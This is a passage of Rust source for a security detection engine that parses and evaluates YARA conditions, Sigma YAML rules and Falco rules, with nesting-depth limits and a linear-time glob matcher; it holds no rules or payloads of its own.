                        .is_some_and(|w| w.eq_ignore_ascii_case("them"))
                {
                    tokens.push(YaraTok::CountOfThem(n));
                    idx += 3;
                } else {
                    return Err(DetectionError::InvalidCondition(format!(
                        "unexpected YARA condition token '{cur}'"
                    )));
                }
            }
        }
    }

    if tokens.is_empty() {
        return Err(DetectionError::InvalidCondition(
            "empty YARA condition".to_string(),
        ));
    }
    Ok(tokens)
}

fn parse_yara_condition(
    input: &str,
    strings: &BTreeMap<String, YaraPattern>,
) -> Result<YaraCondExpr, DetectionError> {
    let tokens = tokenize_yara_condition(input)?;
    let mut pos = 0usize;
    let expr = parse_yara_or(&tokens, &mut pos, 0, strings)?;
    if pos != tokens.len() {
        return Err(DetectionError::InvalidCondition(
            "unexpected trailing tokens in YARA condition".to_string(),
        ));
    }
    Ok(expr)
}

fn parse_yara_or(
    tokens: &[YaraTok],
    pos: &mut usize,
    depth: usize,
    strings: &BTreeMap<String, YaraPattern>,
) -> Result<YaraCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "YARA condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_yara_and(tokens, pos, depth + 1, strings)?;
    while matches!(tokens.get(*pos), Some(YaraTok::Or)) {
        *pos += 1;
        let rhs = parse_yara_and(tokens, pos, depth + 1, strings)?;
        lhs = YaraCondExpr::Or(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_yara_and(
    tokens: &[YaraTok],
    pos: &mut usize,
    depth: usize,
    strings: &BTreeMap<String, YaraPattern>,
) -> Result<YaraCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "YARA condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_yara_not(tokens, pos, depth + 1, strings)?;
    while matches!(tokens.get(*pos), Some(YaraTok::And)) {
        *pos += 1;
        let rhs = parse_yara_not(tokens, pos, depth + 1, strings)?;
        lhs = YaraCondExpr::And(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_yara_not(
    tokens: &[YaraTok],
    pos: &mut usize,
    depth: usize,
    strings: &BTreeMap<String, YaraPattern>,
) -> Result<YaraCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "YARA condition exceeds maximum nesting depth".to_string(),
        ));
    }
    if matches!(tokens.get(*pos), Some(YaraTok::Not)) {
        *pos += 1;
        let inner = parse_yara_not(tokens, pos, depth + 1, strings)?;
        return Ok(YaraCondExpr::Not(Box::new(inner)));
    }
    parse_yara_atom(tokens, pos, depth + 1, strings)
}

fn parse_yara_atom(
    tokens: &[YaraTok],
    pos: &mut usize,
    depth: usize,
    strings: &BTreeMap<String, YaraPattern>,
) -> Result<YaraCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "YARA condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let tok = tokens.get(*pos).ok_or_else(|| {
        DetectionError::InvalidCondition("unexpected end of YARA condition".to_string())
    })?;
    match tok {
        YaraTok::LParen => {
            *pos += 1;
            let inner = parse_yara_or(tokens, pos, depth + 1, strings)?;
            if !matches!(tokens.get(*pos), Some(YaraTok::RParen)) {
                return Err(DetectionError::InvalidCondition(
                    "missing closing `)` in YARA condition".to_string(),
                ));
            }
            *pos += 1;
            Ok(inner)
        }
        YaraTok::AllOfThem => {
            *pos += 1;
            Ok(YaraCondExpr::AllOfThem)
        }
        YaraTok::AnyOfThem => {
            *pos += 1;
            Ok(YaraCondExpr::AnyOfThem)
        }
        YaraTok::NoneOfThem => {
            *pos += 1;
            Ok(YaraCondExpr::NoneOfThem)
        }
        YaraTok::CountOfThem(n) => {
            *pos += 1;
            Ok(YaraCondExpr::CountOfThem(*n))
        }
        YaraTok::AllOfPrefix(p) => {
            *pos += 1;
            Ok(YaraCondExpr::AllOfPrefix(p.clone()))
        }
        YaraTok::AnyOfPrefix(p) => {
            *pos += 1;
            Ok(YaraCondExpr::AnyOfPrefix(p.clone()))
        }
        YaraTok::Var(name) => {
            if !strings.contains_key(name) {
                return Err(DetectionError::InvalidYara(format!(
                    "condition references undefined string '{name}'"
                )));
            }
            *pos += 1;
            Ok(YaraCondExpr::Var(name.clone()))
        }
        _ => Err(DetectionError::InvalidCondition(
            "unexpected operator in YARA condition".to_string(),
        )),
    }
}

// ============================================================================
// 2. Sigma YAML Parser & Deterministic Evaluator
// ============================================================================

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SigmaMatchMode {
    Exact,
    Contains,
    StartsWith,
    EndsWith,
}

#[derive(Debug, Clone)]
struct SigmaFieldClause {
    field: String,
    mode: SigmaMatchMode,
    require_all: bool,
    cased: bool,
    values: Vec<String>,
}

#[derive(Debug, Clone)]
enum SigmaSelection {
    Map(Vec<SigmaFieldClause>),
    MapList(Vec<Vec<SigmaFieldClause>>),
    Keywords(Vec<String>),
}

#[derive(Debug, Clone)]
enum SigmaCondExpr {
    Ident(String),
    OneOfThem,
    AllOfThem,
    OneOfPrefix(String),
    AllOfPrefix(String),
    Not(Box<SigmaCondExpr>),
    And(Box<SigmaCondExpr>, Box<SigmaCondExpr>),
    Or(Box<SigmaCondExpr>, Box<SigmaCondExpr>),
}

#[derive(Debug, Clone, Default)]
struct SigmaLogSource {
    category: Option<String>,
    product: Option<String>,
    service: Option<String>,
}

#[derive(Debug, Clone)]
struct SigmaRule {
    title: String,
    id: Option<String>,
    description: Option<String>,
    level: Option<String>,
    logsource: SigmaLogSource,
    selections: BTreeMap<String, SigmaSelection>,
    condition_raw: String,
    condition: SigmaCondExpr,
}

impl SigmaRule {
    fn evaluate(&self, event: &JsonValue) -> (bool, Vec<String>) {
        let mut results = BTreeMap::new();
        let mut matched_names = Vec::new();
        for (name, sel) in &self.selections {
            let hit = eval_sigma_selection(sel, event);
            results.insert(name.clone(), hit);
            if hit {
                matched_names.push(name.clone());
            }
        }
        let matched = eval_sigma_cond(&self.condition, &results);
        (matched, matched_names)
    }
}

fn parse_sigma_rule(source: &str) -> Result<SigmaRule, DetectionError> {
    let doc: YamlValue =
        serde_yaml_ng::from_str(source).map_err(|e| DetectionError::InvalidSigma(e.to_string()))?;
    let root = doc.as_mapping().ok_or_else(|| {
        DetectionError::InvalidSigma("Sigma rule must be a YAML mapping".to_string())
    })?;

    let title = yaml_map_str(root, "title")
        .filter(|s| !s.trim().is_empty())
        .ok_or_else(|| {
            DetectionError::InvalidSigma("missing required `title` field".to_string())
        })?;
    let id = yaml_map_str(root, "id");
    let description = yaml_map_str(root, "description");
    let level = yaml_map_str(root, "level");

    let logsource = root
        .get(YamlValue::String("logsource".to_string()))
        .and_then(YamlValue::as_mapping)
        .map(|ls| SigmaLogSource {
            category: yaml_map_str(ls, "category"),
            product: yaml_map_str(ls, "product"),
            service: yaml_map_str(ls, "service"),
        })
        .unwrap_or_default();

    let detection = root
        .get(YamlValue::String("detection".to_string()))
        .and_then(YamlValue::as_mapping)
        .ok_or_else(|| {
            DetectionError::InvalidSigma("missing required `detection` mapping".to_string())
        })?;

    let condition_raw = yaml_map_str(detection, "condition")
        .filter(|s| !s.trim().is_empty())
        .ok_or_else(|| {
            DetectionError::InvalidSigma("missing required `detection.condition`".to_string())
        })?;

    let mut selections = BTreeMap::new();
    for (k, v) in detection {
        let Some(key_str) = k.as_str() else {
            continue;
        };
        if key_str == "condition" || key_str == "timeframe" {
            continue;
        }
        let sel = parse_sigma_selection(v)?;
        selections.insert(key_str.to_string(), sel);
    }

    if selections.is_empty() {
        return Err(DetectionError::InvalidSigma(
            "Sigma `detection` block defines no selection or filter entries".to_string(),
        ));
    }

    let condition = parse_sigma_condition(&condition_raw, &selections)?;

    Ok(SigmaRule {
        title,
        id,
        description,
        level,
        logsource,
        selections,
        condition_raw,
        condition,
    })
}

fn parse_sigma_selection(val: &YamlValue) -> Result<SigmaSelection, DetectionError> {
    if let Some(map) = val.as_mapping() {
        return Ok(SigmaSelection::Map(parse_sigma_field_map(map)?));
    }
    if let Some(seq) = val.as_sequence() {
        if seq.is_empty() {
            return Err(DetectionError::InvalidSigma(
                "empty sequence in Sigma selection".to_string(),
            ));
        }
        if seq.iter().all(YamlValue::is_mapping) {
            let mut maps = Vec::with_capacity(seq.len());
            for item in seq {
                if let Some(m) = item.as_mapping() {
                    maps.push(parse_sigma_field_map(m)?);
                }
            }
            return Ok(SigmaSelection::MapList(maps));
        }
        let mut keywords = Vec::with_capacity(seq.len());
        for item in seq {
            keywords.push(yaml_scalar_to_string(item)?);
        }
        return Ok(SigmaSelection::Keywords(keywords));
    }
    Err(DetectionError::InvalidSigma(
        "Sigma selection must be a mapping or sequence".to_string(),
    ))
}

fn parse_sigma_field_map(
    map: &serde_yaml_ng::Mapping,
) -> Result<Vec<SigmaFieldClause>, DetectionError> {
    let mut clauses = Vec::with_capacity(map.len());
    for (k, v) in map {
        let raw_key = k.as_str().ok_or_else(|| {
            DetectionError::InvalidSigma("Sigma field key must be a string".to_string())
        })?;
        let mut parts = raw_key.split('|');
        let field = parts.next().unwrap_or("").trim().to_string();
        if field.is_empty() {
            return Err(DetectionError::InvalidSigma(
                "empty field name in Sigma selection".to_string(),
            ));
        }

        let mut mode = SigmaMatchMode::Exact;
        let mut require_all = false;
        let mut cased = false;
        for modifier in parts {
            match modifier.trim().to_ascii_lowercase().as_str() {
                "contains" => mode = SigmaMatchMode::Contains,
                "startswith" => mode = SigmaMatchMode::StartsWith,
                "endswith" => mode = SigmaMatchMode::EndsWith,
                "all" => require_all = true,
                "cased" => cased = true,
                other => {
                    return Err(DetectionError::InvalidSigma(format!(
                        "unsupported Sigma field modifier '|{other}'"
                    )));
                }
            }
        }

        let values = if let Some(seq) = v.as_sequence() {
            let mut vals = Vec::with_capacity(seq.len());
            for item in seq {
                vals.push(yaml_scalar_to_string(item)?);
            }
            vals
        } else {
            vec![yaml_scalar_to_string(v)?]
        };

        clauses.push(SigmaFieldClause {
            field,
            mode,
            require_all,
            cased,
            values,
        });
    }
    Ok(clauses)
}

fn yaml_scalar_to_string(val: &YamlValue) -> Result<String, DetectionError> {
    match val {
        YamlValue::String(s) => Ok(s.clone()),
        YamlValue::Number(n) => Ok(n.to_string()),
        YamlValue::Bool(b) => Ok(b.to_string()),
        YamlValue::Null => Ok(String::new()),
        _ => Err(DetectionError::InvalidSigma(
            "expected scalar value in Sigma clause".to_string(),
        )),
    }
}

fn yaml_map_str(map: &serde_yaml_ng::Mapping, key: &str) -> Option<String> {
    map.get(YamlValue::String(key.to_string()))
        .and_then(|v| match v {
            YamlValue::String(s) => Some(s.clone()),
            YamlValue::Number(n) => Some(n.to_string()),
            YamlValue::Bool(b) => Some(b.to_string()),
            _ => None,
        })
}

fn eval_sigma_selection(sel: &SigmaSelection, event: &JsonValue) -> bool {
    match sel {
        SigmaSelection::Map(clauses) => clauses.iter().all(|c| eval_sigma_clause(c, event)),
        SigmaSelection::MapList(list) => list
            .iter()
            .any(|clauses| clauses.iter().all(|c| eval_sigma_clause(c, event))),
        SigmaSelection::Keywords(kws) => {
            let text = event.to_string().to_ascii_lowercase();
            kws.iter().any(|kw| text.contains(&kw.to_ascii_lowercase()))
        }
    }
}

fn eval_sigma_clause(clause: &SigmaFieldClause, event: &JsonValue) -> bool {
    let Some(field_val) = lookup_json_field(event, &clause.field) else {
        return false;
    };
    let candidates = json_value_to_strings(field_val);
    if candidates.is_empty() {
        return false;
    }

    let check_one = |pattern: &str| {
        candidates
            .iter()
            .any(|cand| match_string_mode(cand, pattern, clause.mode, clause.cased))
    };

    if clause.require_all {
        !clause.values.is_empty() && clause.values.iter().all(|p| check_one(p))
    } else {
        clause.values.iter().any(|p| check_one(p))
    }
}

fn match_string_mode(haystack: &str, pattern: &str, mode: SigmaMatchMode, cased: bool) -> bool {
    if cased {
        match mode {
            SigmaMatchMode::Exact => {
                if pattern.contains('*') {
                    glob_match(haystack, pattern)
                } else {
                    haystack == pattern
                }
            }
            SigmaMatchMode::Contains => haystack.contains(pattern),
            SigmaMatchMode::StartsWith => haystack.starts_with(pattern),
            SigmaMatchMode::EndsWith => haystack.ends_with(pattern),
        }
    } else {
        let h = haystack.to_ascii_lowercase();
        let p = pattern.to_ascii_lowercase();
        match mode {
            SigmaMatchMode::Exact => {
                if p.contains('*') {
                    glob_match(&h, &p)
                } else {
                    h == p
                }
            }
            SigmaMatchMode::Contains => h.contains(&p),
            SigmaMatchMode::StartsWith => h.starts_with(&p),
            SigmaMatchMode::EndsWith => h.ends_with(&p),
        }
    }
}

/// Strictly linear-time `O(N + M)` `*` glob matcher (zero recursion, zero allocation, zero ReDoS).
fn glob_match(text: &str, pattern: &str) -> bool {
    let mut parts = pattern.split('*');
    let Some(first) = parts.next() else {
        return text == pattern;
    };
    let Some(last) = parts.next_back() else {
        return text == first;
    };

    let Some(rest) = text.strip_prefix(first) else {
        return false;
    };
    let Some(mut rest) = rest.strip_suffix(last) else {
        return false;
    };

    for seg in parts {
        if seg.is_empty() {
            continue;
        }
        let Some(pos) = rest.find(seg) else {
            return false;
        };
        rest = &rest[pos + seg.len()..];
    }
    true
}

fn eval_sigma_cond(expr: &SigmaCondExpr, results: &BTreeMap<String, bool>) -> bool {
    match expr {
        SigmaCondExpr::Ident(name) => results.get(name).copied().unwrap_or(false),
        SigmaCondExpr::OneOfThem => results.values().any(|&v| v),
        SigmaCondExpr::AllOfThem => !results.is_empty() && results.values().all(|&v| v),
        SigmaCondExpr::OneOfPrefix(prefix) => results
            .iter()
            .any(|(k, &v)| k.starts_with(prefix.as_str()) && v),
        SigmaCondExpr::AllOfPrefix(prefix) => {
            let mut count = 0usize;
            for (k, &v) in results {
                if k.starts_with(prefix.as_str()) {
                    count += 1;
                    if !v {
                        return false;
                    }
                }
            }
            count > 0
        }
        SigmaCondExpr::Not(inner) => !eval_sigma_cond(inner, results),
        SigmaCondExpr::And(lhs, rhs) => {
            eval_sigma_cond(lhs, results) && eval_sigma_cond(rhs, results)
        }
        SigmaCondExpr::Or(lhs, rhs) => {
            eval_sigma_cond(lhs, results) || eval_sigma_cond(rhs, results)
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum SigmaTok {
    LParen,
    RParen,
    And,
    Or,
    Not,
    OneOfThem,
    AllOfThem,
    OneOfPrefix(String),
    AllOfPrefix(String),
    Ident(String),
}

fn tokenize_sigma_condition(input: &str) -> Result<Vec<SigmaTok>, DetectionError> {
    let mut raw = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if raw.len() >= MAX_CONDITION_TOKENS {
            return Err(DetectionError::InvalidCondition(format!(
                "Sigma condition exceeded {MAX_CONDITION_TOKENS} tokens"
            )));
        }
        let b = bytes[i];
        if b.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        if b == b'(' {
            raw.push("(".to_string());
            i += 1;
            continue;
        }
        if b == b')' {
            raw.push(")".to_string());
            i += 1;
            continue;
        }
        let start = i;
        while i < bytes.len()
            && !bytes[i].is_ascii_whitespace()
            && bytes[i] != b'('
            && bytes[i] != b')'
        {
            i += 1;
        }
        raw.push(input[start..i].to_string());
    }

    let mut tokens = Vec::new();
    let mut idx = 0usize;
    while idx < raw.len() {
        let cur = raw[idx].as_str();
        let lower = cur.to_ascii_lowercase();
        match lower.as_str() {
            "(" => {
                tokens.push(SigmaTok::LParen);
                idx += 1;
            }
            ")" => {
                tokens.push(SigmaTok::RParen);
                idx += 1;
            }
            "and" => {
                tokens.push(SigmaTok::And);
                idx += 1;
            }
            "or" => {
                tokens.push(SigmaTok::Or);
                idx += 1;
            }
            "not" => {
                tokens.push(SigmaTok::Not);
                idx += 1;
            }
            "1" | "all"
                if raw
                    .get(idx + 1)
                    .is_some_and(|w| w.eq_ignore_ascii_case("of")) =>
            {
                let Some(target) = raw.get(idx + 2) else {
                    return Err(DetectionError::InvalidCondition(
                        "expected target after `of` in Sigma condition".to_string(),
                    ));
                };
                if target.eq_ignore_ascii_case("them") {
                    tokens.push(if lower == "all" {
                        SigmaTok::AllOfThem
                    } else {
                        SigmaTok::OneOfThem
                    });
                } else {
                    let prefix = target.trim_end_matches('*').to_string();
                    tokens.push(if lower == "all" {
                        SigmaTok::AllOfPrefix(prefix)
                    } else {
                        SigmaTok::OneOfPrefix(prefix)
                    });
                }
                idx += 3;
            }
            _ => {
                tokens.push(SigmaTok::Ident(cur.to_string()));
                idx += 1;
            }
        }
    }

    if tokens.is_empty() {
        return Err(DetectionError::InvalidCondition(
            "empty Sigma condition".to_string(),
        ));
    }
    Ok(tokens)
}

fn parse_sigma_condition(
    input: &str,
    selections: &BTreeMap<String, SigmaSelection>,
) -> Result<SigmaCondExpr, DetectionError> {
    let tokens = tokenize_sigma_condition(input)?;
    let mut pos = 0usize;
    let expr = parse_sigma_or(&tokens, &mut pos, 0, selections)?;
    if pos != tokens.len() {
        return Err(DetectionError::InvalidCondition(
            "unexpected trailing tokens in Sigma condition".to_string(),
        ));
    }
    Ok(expr)
}

fn parse_sigma_or(
    tokens: &[SigmaTok],
    pos: &mut usize,
    depth: usize,
    selections: &BTreeMap<String, SigmaSelection>,
) -> Result<SigmaCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Sigma condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_sigma_and(tokens, pos, depth + 1, selections)?;
    while matches!(tokens.get(*pos), Some(SigmaTok::Or)) {
        *pos += 1;
        let rhs = parse_sigma_and(tokens, pos, depth + 1, selections)?;
        lhs = SigmaCondExpr::Or(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_sigma_and(
    tokens: &[SigmaTok],
    pos: &mut usize,
    depth: usize,
    selections: &BTreeMap<String, SigmaSelection>,
) -> Result<SigmaCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Sigma condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_sigma_not(tokens, pos, depth + 1, selections)?;
    while matches!(tokens.get(*pos), Some(SigmaTok::And)) {
        *pos += 1;
        let rhs = parse_sigma_not(tokens, pos, depth + 1, selections)?;
        lhs = SigmaCondExpr::And(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_sigma_not(
    tokens: &[SigmaTok],
    pos: &mut usize,
    depth: usize,
    selections: &BTreeMap<String, SigmaSelection>,
) -> Result<SigmaCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Sigma condition exceeds maximum nesting depth".to_string(),
        ));
    }
    if matches!(tokens.get(*pos), Some(SigmaTok::Not)) {
        *pos += 1;
        let inner = parse_sigma_not(tokens, pos, depth + 1, selections)?;
        return Ok(SigmaCondExpr::Not(Box::new(inner)));
    }
    parse_sigma_atom(tokens, pos, depth + 1, selections)
}

fn parse_sigma_atom(
    tokens: &[SigmaTok],
    pos: &mut usize,
    depth: usize,
    selections: &BTreeMap<String, SigmaSelection>,
) -> Result<SigmaCondExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Sigma condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let tok = tokens.get(*pos).ok_or_else(|| {
        DetectionError::InvalidCondition("unexpected end of Sigma condition".to_string())
    })?;
    match tok {
        SigmaTok::LParen => {
            *pos += 1;
            let inner = parse_sigma_or(tokens, pos, depth + 1, selections)?;
            if !matches!(tokens.get(*pos), Some(SigmaTok::RParen)) {
                return Err(DetectionError::InvalidCondition(
                    "missing closing `)` in Sigma condition".to_string(),
                ));
            }
            *pos += 1;
            Ok(inner)
        }
        SigmaTok::OneOfThem => {
            *pos += 1;
            Ok(SigmaCondExpr::OneOfThem)
        }
        SigmaTok::AllOfThem => {
            *pos += 1;
            Ok(SigmaCondExpr::AllOfThem)
        }
        SigmaTok::OneOfPrefix(p) => {
            *pos += 1;
            Ok(SigmaCondExpr::OneOfPrefix(p.clone()))
        }
        SigmaTok::AllOfPrefix(p) => {
            *pos += 1;
            Ok(SigmaCondExpr::AllOfPrefix(p.clone()))
        }
        SigmaTok::Ident(name) => {
            if !selections.contains_key(name) {
                return Err(DetectionError::InvalidSigma(format!(
                    "condition references unknown selection '{name}'"
                )));
            }
            *pos += 1;
            Ok(SigmaCondExpr::Ident(name.clone()))
        }
        _ => Err(DetectionError::InvalidCondition(
            "unexpected operator in Sigma condition".to_string(),
        )),
    }
}

// ============================================================================
// 3. Falco YAML Parser & Deterministic Evaluator
// ============================================================================

#[derive(Debug, Clone, PartialEq, Eq)]
enum FalcoOp {
    Eq(String),
    Neq(String),
    Contains(String),
    IContains(String),
    StartsWith(String),
    EndsWith(String),
    In(Vec<String>),
    Exists,
}

#[derive(Debug, Clone)]
enum FalcoExpr {
    Pred { field: String, op: FalcoOp },
    Not(Box<FalcoExpr>),
    And(Box<FalcoExpr>, Box<FalcoExpr>),
    Or(Box<FalcoExpr>, Box<FalcoExpr>),
}

#[derive(Debug, Clone)]
struct FalcoRule {
    name: String,
    /// Its name, description and tags, where it may name what it is for.
    labels: String,
    desc: Option<String>,
    priority: Option<String>,
    condition: FalcoExpr,
    /// Why Falco would read it as another rule, so that nothing is run with it.
    refused: Option<String>,
}

impl FalcoRule {
    fn evaluate(&self, event: &JsonValue) -> (bool, Vec<String>) {
        let mut indicators = Vec::new();
        let matched = eval_falco_expr(&self.condition, event, &mut indicators);
        (matched, indicators)
    }
}

/// Whether `map` has something under `key`: not nothing, `false` or an empty list.
fn is_set(map: &serde_yaml_ng::Mapping, key: &str) -> bool {
    match map.get(key) {
        None | Some(YamlValue::Null | YamlValue::Bool(false)) => false,
        Some(YamlValue::Sequence(items)) => !items.is_empty(),
        Some(_) => true,
    }
}

fn not_read(what: &str) -> String {
    format!("Penta does not read `{what}`, and it changes what Falco matches")
}

/// Why Falco would read `rule` as another one than is read here: by a part of it that is not
/// read, or by a later entry for the same rule.
fn unlike_falco(doc: &YamlValue, rule: &serde_yaml_ng::Mapping) -> Option<String> {
    let entries = || doc.as_sequence().into_iter().flatten();
    let appended = entries()
        .filter_map(YamlValue::as_mapping)
        .filter(|item| item.contains_key("list"))
        .find_map(|item| ["append", "override"].into_iter().find(|k| is_set(item, k)));
    let unread = ["exceptions", "append", "override"]
        .into_iter()
        .find(|key| is_set(rule, key));
    if let Some(key) = unread.or(appended) {
        return Some(not_read(key));
    }
    let name = rule.get("rule");
    if entries().filter(|item| item.get("rule") == name).count() > 1 {
        return Some(
            "the file has more than one entry for this rule, and Falco joins them".to_string(),
        );
    }
    (rule.get("enabled").and_then(YamlValue::as_bool) == Some(false))
        .then(|| "the rule is turned off (`enabled: false`), so Falco never fires it".to_string())
}

fn parse_falco_rule(source: &str) -> Result<FalcoRule, DetectionError> {
    let doc: YamlValue =
        serde_yaml_ng::from_str(source).map_err(|e| DetectionError::InvalidFalco(e.to_string()))?;

    let mut lists: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let rule_map = if let Some(map) = doc.as_mapping() {
        map
    } else if let Some(seq) = doc.as_sequence() {
        let mut found = None;
        for item in seq {
            if let Some(m) = item.as_mapping() {
                if let Some(list_name) = yaml_map_str(m, "list")
                    && let Some(items) = m
                        .get(YamlValue::String("items".to_string()))
                        .and_then(YamlValue::as_sequence)
                {
                    let vals: Vec<String> = items
                        .iter()
                        .filter_map(|v| yaml_scalar_to_string(v).ok())
                        .collect();
                    lists.insert(list_name, vals);
                    continue;
                }
                if m.contains_key(YamlValue::String("rule".to_string())) && found.is_none() {
                    found = Some(m);
                }
            }
        }
        found.ok_or_else(|| {
            DetectionError::InvalidFalco("YAML sequence contains no Falco `rule` entry".to_string())
        })?
    } else {
        return Err(DetectionError::InvalidFalco(
            "Falco rule must be a YAML mapping or sequence of mappings".to_string(),
        ));
    };

    let name = yaml_map_str(rule_map, "rule")
        .filter(|s| !s.trim().is_empty())
        .ok_or_else(|| DetectionError::InvalidFalco("missing required `rule` field".to_string()))?;
    let desc = yaml_map_str(rule_map, "desc");
    let priority = yaml_map_str(rule_map, "priority");
    let condition_str = yaml_map_str(rule_map, "condition")
        .filter(|s| !s.trim().is_empty())
        .ok_or_else(|| {
            DetectionError::InvalidFalco("missing required `condition` field".to_string())
        })?;

    let tokens = tokenize_falco_condition(&condition_str)?;
    let mut pos = 0usize;
    let condition = parse_falco_or(&tokens, &mut pos, 0, &lists)?;
    if pos != tokens.len() {
        return Err(DetectionError::InvalidCondition(
            "unexpected trailing tokens in Falco condition".to_string(),
        ));
    }

    let tags: Vec<String> = rule_map
        .get(YamlValue::String("tags".to_string()))
        .and_then(YamlValue::as_sequence)
        .into_iter()
        .flatten()
        .filter_map(|tag| yaml_scalar_to_string(tag).ok())
        .collect();
    let labels = format!(
        "{name}\n{}\n{}",
        desc.as_deref().unwrap_or(""),
        tags.join("\n")
    );
    Ok(FalcoRule {
        name,
        labels,
        desc,
        priority,
        condition,
        refused: unlike_falco(&doc, rule_map),
    })
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum FalcoTok {
    LParen,
    RParen,
    Comma,
    Eq,
    Neq,
    Word(String),
    Quoted(String),
}

fn tokenize_falco_condition(input: &str) -> Result<Vec<FalcoTok>, DetectionError> {
    let bytes = input.as_bytes();
    let mut tokens = Vec::new();
    let mut i = 0usize;

    while i < bytes.len() {
        if tokens.len() >= MAX_CONDITION_TOKENS {
            return Err(DetectionError::InvalidCondition(format!(
                "Falco condition exceeded {MAX_CONDITION_TOKENS} tokens"
            )));
        }
        let b = bytes[i];
        if b.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        match b {
            b'(' => {
                tokens.push(FalcoTok::LParen);
                i += 1;
            }
            b')' => {
                tokens.push(FalcoTok::RParen);
                i += 1;
            }
            b',' => {
                tokens.push(FalcoTok::Comma);
                i += 1;
            }
            b'=' => {
                if i + 1 < bytes.len() && bytes[i + 1] == b'=' {
                    i += 2;
                } else {
                    i += 1;
                }
                tokens.push(FalcoTok::Eq);
            }
            b'!' if i + 1 < bytes.len() && bytes[i + 1] == b'=' => {
                tokens.push(FalcoTok::Neq);
                i += 2;
            }
            b'"' | b'\'' => {
                let quote = b;
                i += 1;
                let mut val = String::new();
                let mut closed = false;
                while i < bytes.len() {
                    let ch = input[i..].chars().next().unwrap_or('\0');
                    let ch_len = ch.len_utf8();
                    if ch == '\\' && i + 1 < bytes.len() {
                        i += 1;
                        let next_ch = input[i..].chars().next().unwrap_or('\0');
                        val.push(next_ch);
                        i += next_ch.len_utf8();
                        continue;
                    }
                    if ch == char::from(quote) {
                        i += ch_len;
                        closed = true;
                        break;
                    }
                    val.push(ch);
                    i += ch_len;
                }
                if !closed {
                    return Err(DetectionError::InvalidCondition(
                        "unterminated string literal in Falco condition".to_string(),
                    ));
                }
                tokens.push(FalcoTok::Quoted(val));
            }
            _ => {
                let start = i;
                while i < bytes.len()
                    && !bytes[i].is_ascii_whitespace()
                    && !matches!(bytes[i], b'(' | b')' | b',' | b'=' | b'!')
                {
                    i += 1;
                }
                if i == start {
                    return Err(DetectionError::InvalidCondition(format!(
                        "unexpected character '{}' in Falco condition",
                        char::from(bytes[i])
                    )));
                }
                tokens.push(FalcoTok::Word(input[start..i].to_string()));
            }
        }
    }

    if tokens.is_empty() {
        return Err(DetectionError::InvalidCondition(
            "empty Falco condition".to_string(),
        ));
    }
    Ok(tokens)
}

fn falco_word_eq(tok: Option<&FalcoTok>, kw: &str) -> bool {
    matches!(tok, Some(FalcoTok::Word(w)) if w.eq_ignore_ascii_case(kw))
}

fn parse_falco_or(
    tokens: &[FalcoTok],
    pos: &mut usize,
    depth: usize,
    lists: &BTreeMap<String, Vec<String>>,
) -> Result<FalcoExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Falco condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_falco_and(tokens, pos, depth + 1, lists)?;
    while falco_word_eq(tokens.get(*pos), "or") {
        *pos += 1;
        let rhs = parse_falco_and(tokens, pos, depth + 1, lists)?;
        lhs = FalcoExpr::Or(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_falco_and(
    tokens: &[FalcoTok],
    pos: &mut usize,
    depth: usize,
    lists: &BTreeMap<String, Vec<String>>,
) -> Result<FalcoExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Falco condition exceeds maximum nesting depth".to_string(),
        ));
    }
    let mut lhs = parse_falco_not(tokens, pos, depth + 1, lists)?;
    while falco_word_eq(tokens.get(*pos), "and") {
        *pos += 1;
        let rhs = parse_falco_not(tokens, pos, depth + 1, lists)?;
        lhs = FalcoExpr::And(Box::new(lhs), Box::new(rhs));
    }
    Ok(lhs)
}

fn parse_falco_not(
    tokens: &[FalcoTok],
    pos: &mut usize,
    depth: usize,
    lists: &BTreeMap<String, Vec<String>>,
) -> Result<FalcoExpr, DetectionError> {
    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Falco condition exceeds maximum nesting depth".to_string(),
        ));
    }
    if falco_word_eq(tokens.get(*pos), "not") {
        *pos += 1;
        let inner = parse_falco_not(tokens, pos, depth + 1, lists)?;
        return Ok(FalcoExpr::Not(Box::new(inner)));
    }
    parse_falco_atom(tokens, pos, depth + 1, lists)
}

fn parse_falco_atom(
    tokens: &[FalcoTok],
    pos: &mut usize,
    depth: usize,
    lists: &BTreeMap<String, Vec<String>>,
) -> Result<FalcoExpr, DetectionError> {
